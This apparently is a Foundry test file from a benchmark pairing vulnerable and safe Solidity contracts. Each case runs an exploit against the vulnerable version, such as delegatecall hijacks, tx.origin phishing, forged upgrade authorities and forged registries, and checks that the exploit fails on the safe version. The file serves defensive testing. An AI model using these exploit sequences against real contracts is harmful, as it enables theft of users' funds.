// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;

import "./Helpers.sol";
import {Executor as V1115} from "../../src/pairs/B1_1/B11_15_vul.sol";
import {Executor as S1115} from "../../src/pairs/B1_1/B11_15_safe.sol";
import {Treasury as V1116} from "../../src/pairs/B1_1/B11_16_vul.sol";
import {Treasury as S1116} from "../../src/pairs/B1_1/B11_16_safe.sol";
import {Proxy as V1209} from "../../src/pairs/B1_2/B12_09_vul.sol";
import {Proxy as S1209} from "../../src/pairs/B1_2/B12_09_safe.sol";
import {Treasury as V1210} from "../../src/pairs/B1_2/B12_10_vul.sol";
import {Treasury as S1210} from "../../src/pairs/B1_2/B12_10_safe.sol";
import {Token as V1211} from "../../src/pairs/B1_2/B12_11_vul.sol";
import {Token as S1211} from "../../src/pairs/B1_2/B12_11_safe.sol";
import {Market as V1212} from "../../src/pairs/B1_2/B12_12_vul.sol";
import {Market as S1212} from "../../src/pairs/B1_2/B12_12_safe.sol";
import {Bridge as V1213, IGuardianRegistry} from "../../src/pairs/B1_2/B12_13_vul.sol";
import {Bridge as S1213, IGuardianRegistry as SIGR} from "../../src/pairs/B1_2/B12_13_safe.sol";
import {Vault as V1214, IAuthority} from "../../src/pairs/B1_2/B12_14_vul.sol";
import {Vault as S1214, IAuthority as SIA} from "../../src/pairs/B1_2/B12_14_safe.sol";
import {ModuleManager as V1215} from "../../src/pairs/B1_2/B12_15_vul.sol";
import {ModuleManager as S1215} from "../../src/pairs/B1_2/B12_15_safe.sol";
import {RewardToken as V2105} from "../../src/pairs/B2_1/B21_05_vul.sol";
import {RewardToken as S2105} from "../../src/pairs/B2_1/B21_05_safe.sol";
import {RebalancePool as V3104} from "../../src/pairs/B3_1/B31_04_vul.sol";
import {RebalancePool as S3104} from "../../src/pairs/B3_1/B31_04_safe.sol";
import {Minter as V3205} from "../../src/pairs/B3_2/B32_05_vul.sol";
import {Minter as S3205} from "../../src/pairs/B3_2/B32_05_safe.sol";
import {Vault as V4303} from "../../src/pairs/B4_3/B43_03_vul.sol";
import {Vault as S4303} from "../../src/pairs/B4_3/B43_03_safe.sol";
import {VoucherToken as V506} from "../../src/pairs/B5/B5_06_vul.sol";
import {VoucherToken as S506} from "../../src/pairs/B5/B5_06_safe.sol";
import {PluginWallet as V6203} from "../../src/pairs/B6_2/B62_03_vul.sol";
import {PluginWallet as S6203} from "../../src/pairs/B6_2/B62_03_safe.sol";
import {Zap as V6303, IERC20 as I6303} from "../../src/pairs/B6_3/B63_03_vul.sol";
import {Zap as S6303, IERC20 as SI6303} from "../../src/pairs/B6_3/B63_03_safe.sol";
import {Guild as V704} from "../../src/pairs/B7/B7_04_vul.sol";
import {Guild as S704} from "../../src/pairs/B7/B7_04_safe.sol";

// A malicious implementation that reports the proxy's admin as its own.
contract FakeImpl {
    address public immutable admin;
    constructor(address admin_) { admin = admin_; }
    function drain(address payable to) external { to.transfer(address(this).balance); }
}

contract FakeRegistry { function isGuardian(address) external pure returns (bool) { return true; } }
contract GuardianRegistry {
    address public immutable guardian;
    constructor(address g) { guardian = g; }
    function isGuardian(address a) external view returns (bool) { return a == guardian; }
}
contract OwnerAuthority {
    address public immutable owner;
    constructor(address o) { owner = o; }
    function checkOwner(address a) external view { require(a == owner, "not owner"); }
    function check(address a) external view { require(a == owner, "not owner"); }
}

contract Phisher2 {
    function claim(address target, bytes calldata data) external returns (bool ok) { (ok,) = target.call(data); }
}

// Calls rebalance only when the reserve, read in the same transaction, makes it pay.
contract Keeper {
    function snipe(address pool) external payable returns (bool) {
        (bool ok, bytes memory ret) = pool.staticcall(abi.encodeWithSignature("reserve()"));
        if (!ok || abi.decode(ret, (uint256)) <= 10 ether) return false;
        (bool done,) = pool.call{value: 0.01 ether}(abi.encodeWithSignature("rebalance()"));
        return done;
    }
    function claim(address pool) external returns (bool ok) { (ok,) = pool.call(abi.encodeWithSignature("claim()")); }
    receive() external payable {}
}

contract Sink { fallback() external payable {} }

contract AddedTest is ACTest {
    function _call(address t, bytes memory d) internal returns (bool ok) { (ok,) = t.call(d); }

    // ---- B.1.1-15: delegatecall executor without guard ----
    function _a1115(address t) internal returns (bool) {
        address h = address(new Hijack());
        vm.prank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("execute(address,bytes)", h, abi.encodeWithSignature("drain(address)", attacker)));
        return ok && attacker.balance == 3 ether;
    }
    function test_B11_15_exploit_vul() public { vm.prank(alice); assertTrue(_a1115(address(new V1115{value: 3 ether}()))); }
    function test_B11_15_exploit_safe() public { vm.prank(alice); assertFalse(_a1115(address(new S1115{value: 3 ether}()))); }
    function _l1115(address t) internal { address h = address(new Hijack()); vm.prank(alice); V1115(payable(t)).execute(h, abi.encodeWithSignature("drain(address)", bob)); assertEq(bob.balance, 3 ether); }
    function test_B11_15_legit_vul() public { vm.prank(alice); _l1115(address(new V1115{value: 3 ether}())); }
    function test_B11_15_legit_safe() public { vm.prank(alice); _l1115(address(new S1115{value: 3 ether}())); }

    // ---- B.1.1-16: the same transfer is reachable from a second, unguarded entry point ----
    function _a1116(address t) internal returns (bool) {
        vm.prank(attacker);
        return _call(t, abi.encodeWithSignature("withdrawAll(address)", attacker)) && attacker.balance == 3 ether;
    }
    function test_B11_16_exploit_vul() public { vm.prank(alice); assertTrue(_a1116(address(new V1116{value: 3 ether}()))); }
    function test_B11_16_exploit_safe() public { vm.prank(alice); assertFalse(_a1116(address(new S1116{value: 3 ether}()))); }
    function _l1116(address t) internal { vm.startPrank(alice); V1116(payable(t)).withdraw(payable(bob), 1 ether); V1116(payable(t)).withdrawAll(payable(bob)); vm.stopPrank(); assertEq(bob.balance, 3 ether); }
    function test_B11_16_legit_vul() public { vm.prank(alice); _l1116(address(new V1116{value: 3 ether}())); }
    function test_B11_16_legit_safe() public { vm.prank(alice); _l1116(address(new S1116{value: 3 ether}())); }

    // ---- B.1.2-09: upgrade authorized by data read from the new implementation ----
    function _d1209(bool safe) internal returns (address p) {
        address impl = address(new Hijack());
        vm.prank(alice);
        p = safe ? address(new S1209(impl)) : address(new V1209(impl));
        vm.deal(p, 2 ether);
    }
    function _a1209(address p) internal returns (bool) {
        FakeImpl f = new FakeImpl(alice);
        vm.startPrank(attacker);
        bool ok = _call(p, abi.encodeWithSignature("upgradeTo(address)", address(f))) && _call(p, abi.encodeWithSignature("drain(address)", attacker));
        vm.stopPrank();
        return ok && attacker.balance == 2 ether;
    }
    function test_B12_09_exploit_vul() public { assertTrue(_a1209(_d1209(false))); }
    function test_B12_09_exploit_safe() public { assertFalse(_a1209(_d1209(true))); }
    function _l1209(address p) internal { FakeImpl f = new FakeImpl(alice); vm.prank(alice); V1209(payable(p)).upgradeTo(address(f)); assertEq(V1209(payable(p)).implementation(), address(f)); }
    function test_B12_09_legit_vul() public { _l1209(_d1209(false)); }
    function test_B12_09_legit_safe() public { _l1209(_d1209(true)); }

    // ---- B.1.2-10: the treasurer role is granted under the operator role (privilege escalation) ----
    function _a1210(address t) internal returns (bool) {
        vm.startPrank(alice); V1210(payable(t)).grantRole(V1210(payable(t)).OPERATOR_ROLE(), attacker); vm.stopPrank();
        vm.startPrank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("addTreasurer(address)", attacker)) && _call(t, abi.encodeWithSignature("pay(address,uint256)", attacker, 3 ether));
        vm.stopPrank();
        return ok && attacker.balance == 3 ether;
    }
    function test_B12_10_exploit_vul() public { vm.prank(alice); assertTrue(_a1210(address(new V1210{value: 3 ether}()))); }
    function test_B12_10_exploit_safe() public { vm.prank(alice); assertFalse(_a1210(address(new S1210{value: 3 ether}()))); }
    // legit: on vul the intended treasurer path also needs the operator role, so the admin holds both
    function _l1210(address t) internal { vm.startPrank(alice); V1210(payable(t)).grantRole(V1210(payable(t)).OPERATOR_ROLE(), alice); V1210(payable(t)).addTreasurer(bob); vm.stopPrank(); vm.prank(bob); V1210(payable(t)).pay(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); }
    function test_B12_10_legit_vul() public { vm.prank(alice); _l1210(address(new V1210{value: 3 ether}())); }
    function test_B12_10_legit_safe() public { vm.prank(alice); _l1210(address(new S1210{value: 3 ether}())); }

    // ---- B.1.2-11: burnFrom spends the allowance in the wrong direction ----
    function _d1211(bool safe) internal returns (address t) { vm.startPrank(alice); t = safe ? address(new S1211(1000)) : address(new V1211(1000)); V1211(t).transfer(bob, 100); vm.stopPrank(); }
    function _a1211(address t) internal returns (bool) {
        vm.startPrank(attacker);
        V1211(t).approve(bob, 100);   // the attacker approves the victim
        bool ok = _call(t, abi.encodeWithSignature("burnFrom(address,uint256)", bob, 100));
        vm.stopPrank();
        return ok && V1211(t).balanceOf(bob) == 0;
    }
    function test_B12_11_exploit_vul() public { assertTrue(_a1211(_d1211(false))); }
    function test_B12_11_exploit_safe() public { assertFalse(_a1211(_d1211(true))); }
    // legit: approvals in both directions, so the burn passes whichever direction the code spends
    function _l1211(address t) internal { vm.prank(bob); V1211(t).approve(alice, 50); vm.prank(alice); V1211(t).approve(bob, 50); vm.prank(alice); V1211(t).burnFrom(bob, 50); assertEq(V1211(t).balanceOf(bob), 50); }
    function test_B12_11_legit_vul() public { _l1211(_d1211(false)); }
    function test_B12_11_legit_safe() public { _l1211(_d1211(true)); }

    // ---- B.1.2-12: sender taken from appended calldata without checking the forwarder ----
    function _a1212(address t) internal returns (bool) {
        vm.prank(attacker);
        bool ok = _call(t, abi.encodePacked(bytes4(keccak256("pause()")), alice));
        return ok && V1212(t).paused();
    }
    function test_B12_12_exploit_vul() public { vm.prank(alice); assertTrue(_a1212(address(new V1212(address(0xF0)))) ); }
    function test_B12_12_exploit_safe() public { vm.prank(alice); assertFalse(_a1212(address(new S1212(address(0xF0)))) ); }
    function _l1212(address t) internal { vm.prank(alice); V1212(t).pause(); assertTrue(V1212(t).paused()); }
    function test_B12_12_legit_vul() public { vm.prank(alice); _l1212(address(new V1212(address(0xF0)))); }
    function test_B12_12_legit_safe() public { vm.prank(alice); _l1212(address(new S1212(address(0xF0)))); }

    // ---- B.1.2-13: unpause authorized by a caller-supplied registry ----
    function _d1213(bool safe) internal returns (address t) { address r = address(new GuardianRegistry(alice)); t = safe ? address(new S1213(SIGR(r))) : address(new V1213(IGuardianRegistry(r))); }
    function _a1213(address t) internal returns (bool) {
        address fake = address(new FakeRegistry());
        vm.prank(attacker);
        return _call(t, abi.encodeWithSignature("unpause(address)", fake)) && !V1213(t).paused();
    }
    function test_B12_13_exploit_vul() public { assertTrue(_a1213(_d1213(false))); }
    function test_B12_13_exploit_safe() public { assertFalse(_a1213(_d1213(true))); }
    function _l1213(address t) internal { address r = address(V1213(t).registry()); vm.prank(alice); V1213(t).unpause(IGuardianRegistry(r)); assertFalse(V1213(t).paused()); }
    function test_B12_13_legit_vul() public { _l1213(_d1213(false)); }
    function test_B12_13_legit_safe() public { _l1213(_d1213(true)); }

    // ---- B.1.2-14: the authority's revert is swallowed by try/catch before selfdestruct ----
    function _d1214(bool safe) internal returns (address t) { address a = address(new OwnerAuthority(alice)); vm.prank(alice); t = safe ? address(new S1214{value: 2 ether}(SIA(a))) : address(new V1214{value: 2 ether}(IAuthority(a))); }
    function _a1214(address t) internal returns (bool) { vm.prank(attacker); return _call(t, abi.encodeWithSignature("close(address)", attacker)) && attacker.balance == 2 ether; }
    function test_B12_14_exploit_vul() public { assertTrue(_a1214(_d1214(false))); }
    function test_B12_14_exploit_safe() public { assertFalse(_a1214(_d1214(true))); }
    function _l1214(address t) internal { vm.prank(alice); V1214(payable(t)).close(payable(bob)); assertEq(bob.balance, 2 ether); }
    function test_B12_14_legit_vul() public { _l1214(_d1214(false)); }
    function test_B12_14_legit_safe() public { _l1214(_d1214(true)); }

    // ---- B.1.2-15: the success flag of the authorization call is ignored before delegatecall ----
    function _d1215(bool safe) internal returns (address t) { address a = address(new OwnerAuthority(alice)); vm.prank(alice); t = safe ? address(new S1215{value: 3 ether}(a)) : address(new V1215{value: 3 ether}(a)); }
    function _a1215(address t) internal returns (bool) {
        address h = address(new Hijack());
        vm.prank(attacker);
        return _call(t, abi.encodeWithSignature("execute(address,bytes)", h, abi.encodeWithSignature("drain(address)", attacker))) && attacker.balance == 3 ether;
    }
    function test_B12_15_exploit_vul() public { assertTrue(_a1215(_d1215(false))); }
    function test_B12_15_exploit_safe() public { assertFalse(_a1215(_d1215(true))); }
    function _l1215(address t) internal { address h = address(new Hijack()); vm.prank(alice); V1215(payable(t)).execute(h, abi.encodeWithSignature("drain(address)", bob)); assertEq(bob.balance, 3 ether); }
    function test_B12_15_legit_vul() public { _l1215(_d1215(false)); }
    function test_B12_15_legit_safe() public { _l1215(_d1215(true)); }

    // ---- B.2.1-05: minter role checked on tx.origin ----
    function _a2105(address t) internal returns (bool) {
        Phisher2 p = new Phisher2();
        vm.prank(alice, alice);   // the minter interacts with the attacker's contract
        bool ok = p.claim(t, abi.encodeWithSignature("mint(address,uint256)", attacker, 1e24));
        return ok && V2105(t).balanceOf(attacker) == 1e24;
    }
    function test_B21_05_exploit_vul() public { vm.prank(alice); assertTrue(_a2105(address(new V2105()))); }
    function test_B21_05_exploit_safe() public { vm.prank(alice); assertFalse(_a2105(address(new S2105()))); }
    function _l2105(address t) internal { vm.prank(alice, alice); V2105(t).mint(bob, 5); assertEq(V2105(t).balanceOf(bob), 5); }
    function test_B21_05_legit_vul() public { vm.prank(alice); _l2105(address(new V2105())); }
    function test_B21_05_legit_safe() public { vm.prank(alice); _l2105(address(new S2105())); }

    // ---- B.3.1-04: keeper reward depends on a reserve read in the same transaction ----
    function _d3104(bool safe) internal returns (address t) {
        t = safe ? address(new S3104()) : address(new V3104());
        vm.deal(t, 5 ether);                                     // reward budget
        vm.deal(bob, 11 ether); vm.prank(bob); V3104(payable(t)).deposit{value: 11 ether}();   // reserve above target
    }
    function _a3104(address t) internal returns (bool) {
        Keeper k = new Keeper(); vm.deal(address(k), 0.01 ether);
        if (!k.snipe(t)) return false;
        vm.roll(block.number + 1);
        return k.claim(t) && address(k).balance == 1 ether;
    }
    function test_B31_04_exploit_vul() public { assertTrue(_a3104(_d3104(false))); }
    function test_B31_04_exploit_safe() public { assertFalse(_a3104(_d3104(true))); }
    function _l3104(address t) internal { vm.deal(alice, 1 ether); vm.prank(alice); V3104(payable(t)).rebalance{value: 0.01 ether}(); vm.roll(block.number + 1); uint256 b = alice.balance; vm.prank(alice); V3104(payable(t)).claim(); assertEq(alice.balance, b + 1 ether); }
    function test_B31_04_legit_vul() public { _l3104(_d3104(false)); }
    function test_B31_04_legit_safe() public { _l3104(_d3104(true)); }

    // ---- B.3.2-05: role-granting helper declared public ----
    function _a3205(address t) internal returns (bool) {
        vm.startPrank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("_addMinter(address)", attacker)) && _call(t, abi.encodeWithSignature("mint(address,uint256)", attacker, 1e24));
        vm.stopPrank();
        return ok && V3205(t).balanceOf(attacker) == 1e24;
    }
    function test_B32_05_exploit_vul() public { vm.prank(alice); assertTrue(_a3205(address(new V3205()))); }
    function test_B32_05_exploit_safe() public { vm.prank(alice); assertFalse(_a3205(address(new S3205()))); }
    function _l3205(address t) internal { vm.prank(alice); V3205(t).addMinter(bob); vm.prank(bob); V3205(t).mint(bob, 7); assertEq(V3205(t).balanceOf(bob), 7); }
    function test_B32_05_legit_vul() public { vm.prank(alice); _l3205(address(new V3205())); }
    function test_B32_05_legit_safe() public { vm.prank(alice); _l3205(address(new S3205())); }

    // ---- B.4.3-03: the derived override drops the parent's one-time restriction ----
    function _a4303(address t) internal returns (bool) {
        vm.deal(t, 2 ether);
        vm.startPrank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("initialize(address)", attacker)) && _call(t, abi.encodeWithSignature("withdraw(address)", attacker));
        vm.stopPrank();
        return ok && attacker.balance == 2 ether;
    }
    function test_B43_03_exploit_vul() public { assertTrue(_a4303(address(new V4303(alice)))); }
    function test_B43_03_exploit_safe() public { assertFalse(_a4303(address(new S4303(alice)))); }
    function _l4303(address t) internal { vm.deal(t, 1 ether); vm.prank(alice); V4303(payable(t)).withdraw(payable(bob)); assertEq(bob.balance, 1 ether); }
    function test_B43_03_legit_vul() public { _l4303(address(new V4303(alice))); }
    function test_B43_03_legit_safe() public { _l4303(address(new S4303(alice))); }

    // ---- B.5-06: a valid signature from a signer who is not an issuer ----
    address signer; uint256 sk; address forger; uint256 fk;
    function setUp() public override { super.setUp(); (signer, sk) = makeAddrAndKey("issuer"); (forger, fk) = makeAddrAndKey("forger"); }
    function _voucher(address t, uint256 key, address to, uint256 amount, uint256 id) internal returns (bool) {
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(key, keccak256(abi.encodePacked(t, block.chainid, to, amount, id)));
        return _call(t, abi.encodeWithSignature("redeem(address,uint256,uint256,uint8,bytes32,bytes32)", to, amount, id, v, r, s));
    }
    function _a506(address t) internal returns (bool) { vm.prank(attacker); return _voucher(t, fk, attacker, 1e24, 1) && V506(t).balanceOf(attacker) == 1e24; }
    function test_B5_06_exploit_vul() public { vm.prank(signer); assertTrue(_a506(address(new V506()))); }
    function test_B5_06_exploit_safe() public { vm.prank(signer); assertFalse(_a506(address(new S506()))); }
    function _l506(address t) internal { assertTrue(_voucher(t, sk, bob, 9, 1)); assertEq(V506(t).balanceOf(bob), 9); }
    function test_B5_06_legit_vul() public { vm.prank(signer); _l506(address(new V506())); }
    function test_B5_06_legit_safe() public { vm.prank(signer); _l506(address(new S506())); }

    // ---- B.6.2-03: delegation destination accepted because it is a contract ----
    function _a6203(address t) internal returns (bool) {
        address h = address(new Hijack());
        vm.prank(attacker);
        return _call(t, abi.encodeWithSignature("runPlugin(address,bytes)", h, abi.encodeWithSignature("drain(address)", attacker))) && attacker.balance == 3 ether;
    }
    function test_B62_03_exploit_vul() public { vm.prank(alice); assertTrue(_a6203(address(new V6203{value: 3 ether}()))); }
    function test_B62_03_exploit_safe() public { vm.prank(alice); assertFalse(_a6203(address(new S6203{value: 3 ether}()))); }
    function _l6203(address t) internal { address h = address(new Hijack()); vm.startPrank(alice); V6203(payable(t)).addPlugin(h); V6203(payable(t)).runPlugin(h, abi.encodeWithSignature("drain(address)", bob)); vm.stopPrank(); assertEq(bob.balance, 3 ether); }
    function test_B62_03_legit_vul() public { vm.prank(alice); _l6203(address(new V6203{value: 3 ether}())); }
    function test_B62_03_legit_safe() public { vm.prank(alice); _l6203(address(new S6203{value: 3 ether}())); }

    // ---- B.6.3-03: permitted destinations include the token users approved to the router ----
    function _d6303(bool safe) internal returns (address z, MockToken tok) {
        tok = new MockToken();
        z = safe ? address(new S6303(SI6303(address(tok)))) : address(new V6303(I6303(address(tok))));
        tok.mint(bob, 100); vm.prank(bob); tok.approve(z, type(uint256).max);
    }
    function _a6303(address z, MockToken tok) internal returns (bool) {
        vm.prank(attacker);
        bool ok = _call(z, abi.encodeWithSignature("deposit(uint256,address,bytes)", 0, address(tok), abi.encodeWithSignature("transferFrom(address,address,uint256)", bob, attacker, 100)));
        return ok && tok.balanceOf(attacker) == 100;
    }
    function test_B63_03_exploit_vul() public { (address z, MockToken t) = _d6303(false); assertTrue(_a6303(z, t)); }
    function test_B63_03_exploit_safe() public { (address z, MockToken t) = _d6303(true); assertFalse(_a6303(z, t)); }
    function _l6303(address z, MockToken tok) internal { address s = address(new Sink()); vm.prank(bob); V6303(z).deposit(10, s, ""); assertEq(tok.balanceOf(z), 10); }
    function test_B63_03_legit_vul() public { (address z, MockToken t) = _d6303(false); _l6303(z, t); }
    function test_B63_03_legit_safe() public { (address z, MockToken t) = _d6303(true); _l6303(z, t); }

    // ---- B.7-04: revoking every member's role over a list anyone can grow ----
    function _fill4(address t, uint256 n) internal { for (uint256 i = 0; i < n; i++) { vm.prank(address(uint160(0x400000 + i))); V704(t).join(); } }
    function _a704(address t, bool safe) internal returns (bool blocked) {
        _fill4(t, 6000);
        vm.prank(alice);
        (bool ok,) = safe ? t.call{gas: 30_000_000}(abi.encodeWithSignature("revokeAll(uint256)", 500))
                          : t.call{gas: 30_000_000}(abi.encodeWithSignature("revokeAll()"));
        blocked = !ok;
    }
    function test_B7_04_exploit_vul() public { vm.prank(alice); assertTrue(_a704(address(new V704()), false)); }
    function test_B7_04_exploit_safe() public { vm.prank(alice); assertFalse(_a704(address(new S704()), true)); }
    function test_B7_04_legit_vul() public { vm.prank(alice); V704 v = new V704(); _fill4(address(v), 3); vm.prank(alice); v.revokeAll(); assertFalse(v.hasRole(v.MEMBER_ROLE(), address(0x400000))); }
    function test_B7_04_legit_safe() public { vm.prank(alice); S704 s = new S704(); _fill4(address(s), 3); vm.prank(alice); s.revokeAll(10); assertFalse(s.hasRole(s.MEMBER_ROLE(), address(0x400000))); }
}
